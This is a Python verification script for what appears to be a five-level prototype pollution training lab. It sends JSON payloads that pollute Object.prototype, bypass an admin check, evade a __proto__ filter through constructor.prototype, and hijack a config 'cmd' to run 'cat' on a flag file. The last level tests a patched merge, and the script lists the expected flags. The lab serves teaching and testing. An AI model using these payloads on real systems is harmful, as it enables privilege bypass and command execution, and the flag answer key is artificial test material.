#!/usr/bin/env python3
"""一键验证五关。每关前 /reset 清原型，避免串关。

用法：
    python3 poc/verify.py
"""

import sys

from _util import get, post, show

EXPECTED = {
    "l1": "FLAG{pp_l1_proto_polluted_2026}",
    "l2": "FLAG{pp_l2_admin_bypass_2026}",
    "l3": "FLAG{pp_l3_constructor_bypass_2026}",
    "l4": "FLAG{pp_l4_config_hijack_rce_2026}",
    "l5": "FLAG{pp_l5_patch_works_2026}",
}


def claim(key, got):
    want = EXPECTED[key]
    if got != want:
        raise AssertionError(f"{key}: expected {want!r}, got {got!r}")
    print(f"\n[PASS] {key}: {got}")


def pollute(payload, endpoint="/api/merge"):
    """发污染请求。用 JSON 字符串构造，因为对象字面量的 __proto__ 是 setter。"""
    import json
    _, body = post(endpoint, json.loads(payload))
    return body


def main():
    print("Prototype pollution lab — 5 levels")

    # L1: __proto__.polluted = yes 打进 Object.prototype
    get("/reset")
    pollute('{"__proto__":{"polluted":"yes"}}')
    _, probe = get("/api/probe?key=polluted")
    show("L1 probe Object.prototype.polluted", probe)
    assert probe.get("value") == "yes", "pollution failed"
    claim("l1", probe["flag"])

    # L2: isAdmin 从原型链继承，用户对象本身没有这个属性
    get("/reset")
    pollute('{"__proto__":{"isAdmin":true}}')
    _, admin = get("/admin")
    show("L2 admin via inherited isAdmin", admin)
    assert admin.get("ok") is True, "admin bypass failed"
    claim("l2", admin["flag"])

    # L3: __proto__ 被过滤，走 constructor.prototype 路径
    get("/reset")
    pollute('{"constructor":{"prototype":{"bypassed":"constructor-path"}}}',
            endpoint="/api/merge-filtered")
    _, probe = get("/api/probe?key=bypassed")
    show("L3 constructor.prototype bypass", probe)
    assert probe.get("value") == "constructor-path", "constructor path failed"
    claim("l3", probe["flag"])

    # L4: 配置对象 cfg 从原型链继承 cmd，污染后执行 cat flag
    get("/reset")
    pollute('{"__proto__":{"cmd":"cat /flags/l4.flag"}}')
    _, diag = get("/api/diag")
    show("L4 config hijack -> RCE", diag)
    assert diag.get("ok") is True, f"diag failed: {diag}"
    claim("l4", diag["output"].strip().splitlines()[-1])

    # L5: 修复版 merge 用白名单，原型保持干净
    get("/reset")
    pollute('{"__proto__":{"polluted":"yes","isAdmin":true}}',
            endpoint="/api/merge-safe")
    _, state = get("/api/state")
    show("L5 prototype state after safe merge", state)
    assert state["injected"] == [], f"safe merge polluted prototype: {state}"
    _, check = get("/api/safe-check")
    show("L5 safe check", check)
    assert check.get("clean") is True, "safe check failed"
    claim("l5", check["flag"])

    print("\n=== ALL 5 LEVELS PASS ===")
    return 0


if __name__ == "__main__":
    sys.exit(main())
